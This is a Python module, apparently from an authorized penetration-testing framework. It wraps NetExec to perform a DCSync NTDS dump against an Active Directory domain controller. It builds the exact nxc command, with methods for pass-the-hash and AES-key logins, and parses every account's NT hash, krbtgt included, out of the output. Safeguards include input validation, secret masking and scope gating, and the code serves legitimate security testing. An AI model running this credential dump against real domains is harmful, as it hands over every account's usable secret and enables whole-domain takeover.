"""Typed wrapper around NetExec's NTDS dump over DRSUAPI: a DCSync.

DCSync (MITRE ATT&CK T1003.006) asks a domain controller, over the directory-replication protocol
(MS-DRSR GetNCChanges), for the secrets of domain accounts — exactly what a replica DC would ask.
With replication rights (held by Domain/Enterprise Admins) it returns the NT hash of every account
in the domain, krbtgt included. It is the single highest-impact credential operation in AD: one
run is the whole domain. It needs an already-privileged login (this is post-exploitation, not a
foothold), which is why it is classified `intrusive` and gated like Kerberoast.

HYGIENE IS CRITICAL AND STRUCTURAL HERE. The run output IS every NT hash in the domain. A bug that
leaks one leaks all of them at once, and the dump includes krbtgt (the golden-ticket key). So, as
for the other credential tools but with no room for error: the hashes leave the runner for the
depot (encrypted) and NOWHERE ELSE on disk — never a raw_dir artifact — and only COUNTS and account
NAMES reach the evidence log. parse_ntds pulls the NT hash out; the account is strictly filtered.

Like the other tool modules this is DATA: the request model is the allowlist, every flag a field,
the runner execs the argument vector with no shell. The privileged login is revealed from the depot
at run time, masked in every logged command, and passed verbatim only to exec.
"""

from __future__ import annotations

import ipaddress
import re
from enum import Enum

from pydantic import BaseModel, ConfigDict, field_validator, model_validator

from ..policy.scope import ActionClass

# Replicating the directory's secrets is the highest-impact credential attack in AD.
ACTION_CLASS = ActionClass.intrusive

MAX_HASHES = 100000  # a full domain can be large; still bounded

_SAFE_ARG = re.compile(r"^[A-Za-z0-9_.,:/@=-]+$")  # structural args only, never the secret
_CONTROL = re.compile(r"[\x00-\x1f\x7f]")
_HEX = re.compile(r"^[0-9a-fA-F]+$")
_FQDN = re.compile(
    r"^(?=.{1,253}$)[A-Za-z0-9_]([A-Za-z0-9_-]{0,61}[A-Za-z0-9_])?"
    r"(\.[A-Za-z0-9_]([A-Za-z0-9_-]{0,61}[A-Za-z0-9_])?)*$"
)
_USERNAME = re.compile(r"^[^@\s\\/:*?\"<>|\x00-\x1f]{1,256}(@[A-Za-z0-9_.-]{1,253})?$")
_LOOT_ID = re.compile(r"^[A-Za-z0-9_-]{1,64}$")
_SAM = re.compile(r"^[A-Za-z0-9._ -]{1,256}\$?$")  # the account a hash belongs to (may hold spaces)
_BLANK_LM = "aad3b435b51404eeaad3b435b51404ee"

# impacket's NTDS/secretsdump NTLM line, which NetExec prints via logger.highlight (status suffix
# already stripped): optional `DOMAIN\`, then user:rid:lmhash:nthash:::  (the trailing :::
# are the unused lastlogon/pwdlastset fields). Confirmed against NetExec's own DB parser, which
# splits this exact shape.
_NTDS = re.compile(
    r"^(?:(?P<domain>[^\\:\s]{1,253})\\)?(?P<user>[^:\r\n]{1,256}):(?P<rid>\d{1,10}):"
    r"(?P<lm>[0-9a-fA-F]{32}):(?P<nt>[0-9a-fA-F]{32}):::\s*$"
)


class Method(str, Enum):
    drsuapi = "drsuapi"  # DCSync proper: replicate over MS-DRSR. The default.
    vss = "vss"          # shadow-copy the NTDS.dit on disk instead (needs local admin on the DC)


class DcsyncRequest(BaseModel):
    """A runnable NTDS dump: the DC, the privileged login, one secret, and the scope of the dump."""

    model_config = ConfigDict(extra="forbid")

    domain: str
    username: str
    domain_controller: str  # IP or hostname; the plan's policy target
    # exactly one secret (a privileged login)
    password: str | None = None
    nt_hash: str | None = None
    lm_hash: str | None = None
    aes_key: str | None = None

    method: Method = Method.drsuapi
    just_user: str | None = None   # dump only this account (e.g. krbtgt) instead of the whole domain
    enabled_only: bool = False     # only enabled accounts

    @field_validator("domain")
    @classmethod
    def _domain(cls, value: str) -> str:
        value = value.strip().rstrip(".").lower()
        if not _FQDN.match(value) or "." not in value:
            raise ValueError("domain must be a fully qualified AD domain, e.g. corp.example")
        return value

    @field_validator("username")
    @classmethod
    def _username(cls, value: str) -> str:
        value = value.strip()
        if not _USERNAME.match(value):
            raise ValueError("username: sAMAccountName or user@domain, no spaces or control characters")
        return value

    @field_validator("just_user")
    @classmethod
    def _just_user(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip()
        if not value or not _SAM.match(value) or " " in value:
            raise ValueError("just_user: a single sAMAccountName, no spaces or control characters")
        return value

    @field_validator("domain_controller")
    @classmethod
    def _dc(cls, value: str) -> str:
        value = value.strip()
        try:
            ipaddress.ip_address(value)
        except ValueError:
            if not _FQDN.match(value.rstrip(".")):
                raise ValueError("domain controller: an IP address or a hostname")
        return value

    @field_validator("password")
    @classmethod
    def _password(cls, value: str | None) -> str | None:
        if value is None:
            return None
        if _CONTROL.search(value) or not value:
            raise ValueError("password must not be empty or contain control characters")
        return value

    @field_validator("nt_hash", "lm_hash")
    @classmethod
    def _nt(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip().lower()
        if len(value) != 32 or not _HEX.match(value):
            raise ValueError("hash must be 32 hex characters (one half of an LM:NT pair)")
        return value

    @field_validator("aes_key")
    @classmethod
    def _aes(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip().lower()
        if len(value) not in (32, 64) or not _HEX.match(value):
            raise ValueError("aes_key must be 32 (AES-128) or 64 (AES-256) hex characters")
        return value

    @model_validator(mode="after")
    def _one_secret(self) -> DcsyncRequest:
        if sum([self.password is not None, self.nt_hash is not None, self.aes_key is not None]) != 1:
            raise ValueError("give exactly one of: password, nt_hash, aes_key (a privileged login)")
        if self.lm_hash is not None and self.nt_hash is None:
            raise ValueError("lm_hash only pairs with nt_hash")
        return self

    def action_class(self) -> ActionClass:
        return ACTION_CLASS

    def _hashes(self) -> str:
        return f"{self.lm_hash or _BLANK_LM}:{self.nt_hash}"


class DcsyncSpec(BaseModel):
    """The persistable part: everything but the secret. The plan stores this and names a depot
    item (credential_id); the engine reveals the privileged login at run time and calls
    to_request(). domain_controller is the policy target (scope + egress check it)."""

    model_config = ConfigDict(extra="forbid")

    domain: str
    username: str
    domain_controller: str
    credential_id: str
    method: Method = Method.drsuapi
    just_user: str | None = None
    enabled_only: bool = False

    _domain = field_validator("domain")(DcsyncRequest._domain.__func__)
    _username = field_validator("username")(DcsyncRequest._username.__func__)
    _dc = field_validator("domain_controller")(DcsyncRequest._dc.__func__)
    _just_user = field_validator("just_user")(DcsyncRequest._just_user.__func__)

    @field_validator("credential_id")
    @classmethod
    def _credential(cls, value: str) -> str:
        value = value.strip()
        if not _LOOT_ID.match(value):
            raise ValueError("credential_id must be a depot loot id")
        return value

    def action_class(self) -> ActionClass:
        return ACTION_CLASS

    def to_request(self, **secret) -> DcsyncRequest:
        return DcsyncRequest(
            domain=self.domain, username=self.username, domain_controller=self.domain_controller,
            method=self.method, just_user=self.just_user, enabled_only=self.enabled_only, **secret,
        )


def build_argv(req: DcsyncRequest, *, mask: bool = False) -> list[str]:
    """The exact argument vector for an NTDS dump. mask=True stars the secret. The runner reads the
    hashes from stdout, so no output file is placed; the runner execs this list (no shell)."""
    stars = "********"
    argv = ["nxc", "smb", req.domain_controller, "-u", req.username, "-d", req.domain]
    if req.password is not None:
        argv += ["-p", stars if mask else req.password]
    elif req.nt_hash is not None:
        argv += ["-H", stars if mask else req._hashes()]
    else:  # aes_key
        argv += ["--aesKey", stars if mask else req.aes_key]
    argv += ["--ntds", req.method.value]
    if req.just_user is not None:
        argv += ["--user", req.just_user]
    if req.enabled_only:
        argv += ["--enabled"]

    secret_values = {req.password, req.aes_key, req._hashes() if req.nt_hash else None, stars}
    for arg in argv:
        if arg in secret_values:
            continue
        if not _SAFE_ARG.match(arg):
            raise ValueError(f"refusing unsafe argument: {arg!r}")
    return argv


def render_command(req: DcsyncRequest) -> str:
    """Command line for the operator to run by hand, with the secret masked."""
    return " ".join(build_argv(req, mask=True))


def parse_ntds(text: str) -> list[dict]:
    """Pull {account, realm, nt_hash} out of an NTDS dump: one per account line. Only the NT hash
    is kept (the usable secret for pass-the-hash); the account is strictly filtered so a crafted
    name cannot smuggle anything through. Machine accounts (trailing $) and history lines are
    skipped, matching NetExec's own credential store. krbtgt (no $) is kept."""
    out: list[dict] = []
    seen: set[str] = set()
    for line in text.splitlines():
        match = _NTDS.match(line.strip())
        if not match:
            continue
        account = match.group("user").strip()
        if account.endswith("$") or "_history" in account or not _SAM.match(account):
            continue
        realm = (match.group("domain") or "").strip().lower()
        nt = match.group("nt").lower()
        key = f"{realm}\\{account.lower()}"
        if key in seen:
            continue
        seen.add(key)
        out.append({"account": account, "realm": realm, "nt_hash": nt})
        if len(out) >= MAX_HASHES:
            break
    return out
